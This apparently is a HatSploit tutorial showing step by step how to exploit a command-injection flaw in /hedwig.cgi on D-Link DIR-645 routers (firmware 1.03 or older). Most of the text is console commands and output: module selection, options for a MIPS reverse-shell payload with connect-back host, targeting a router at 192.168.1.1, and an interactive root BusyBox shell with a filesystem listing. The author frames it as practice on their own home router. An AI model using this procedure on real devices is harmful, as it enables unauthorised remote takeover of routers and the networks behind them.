HatSploit has a lot of exploits for IoT devices like routers, for example `exploit/unix/dlink/hedwig_code_execution` - exploit for D-Link DIR-645 routers with firmware `<= 1.03`. This exploit intended to exploit critical remote code execution vulnerability in `/hedwig.cgi` that can lead to OS command injection.

## Practising

First, we need to select this module in HatSploit and configure options.

```
(hsf)> use exploit/unix/dlink/hedwig_code_execution
[*] Using default payload linux/mipsle/shell_reverse_tcp...
(hsf: exploit: D-Link hedwig Remote Code Execution)> show options
 
Module Options (exploit/unix/dlink/hedwig_code_execution):
 
    Option     Value                             Required    Description                        
    ------     -----                             --------    -----------                        
    BLINDER    no                                no          Use Blinder instead of payload.    
    LHOST      0.0.0.0                           yes         Local host to listen on.           
    LPORT      8888                              yes         Local port to listen on.           
    PAYLOAD    linux/mipsle/shell_reverse_tcp    yes         Payload to use.                    
    RHOST                                        yes         Remote host.                       
    RPORT      80                                yes         Remote port.                       
 
 
Payload Options (linux/mipsle/shell_reverse_tcp):
 
    Option    Value           Required    Description           
    ------    -----           --------    -----------           
    CBHOST    192.168.1.95    yes         Connect-back host.    
    CBPORT    8888            yes         Connect-back port.    
 
(hsf: exploit: D-Link hedwig Remote Code Execution)> 
```

The module has `linux/mipsle/shell_reverse_tcp` payload pre-configured, so we do not need to set up it manually. Now we need to set our target, for me, it will be my home router - `192.168.1.1` on port `80`.

```
(hsf: exploit: D-Link hedwig Remote Code Execution)> set rhost 192.168.1.1
[i] RHOST ==> 192.168.1.1
(hsf: exploit: D-Link hedwig Remote Code Execution)> run
[*] Exploiting 192.168.1.1...
[*] Sending payload stage...
[*] Listening on port 8888...
[*] Executing payload...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: D-Link hedwig Remote Code Execution)>
```

Exploit completed and we got our session.

```
(hsf: exploit: D-Link hedwig Remote Code Execution)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host           Port    Latitude      Longitude    
    --    --------    ----     ----           ----    --------      ---------    
    0     linux       shell    192.168.1.1    8888    [redacted]    [redacted]
 
(hsf: exploit: D-Link hedwig Remote Code Execution)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

ash -i


BusyBox v1.14.1 (2012-10-08 15:39:56 CST) built-in shell (ash)
Enter 'help' for a list of built-in commands.

# ls /
www
var
usr
tmp
sys
sbin
proc
mnt
lib
include
htdocs
home
etc
dev
bin
# 
```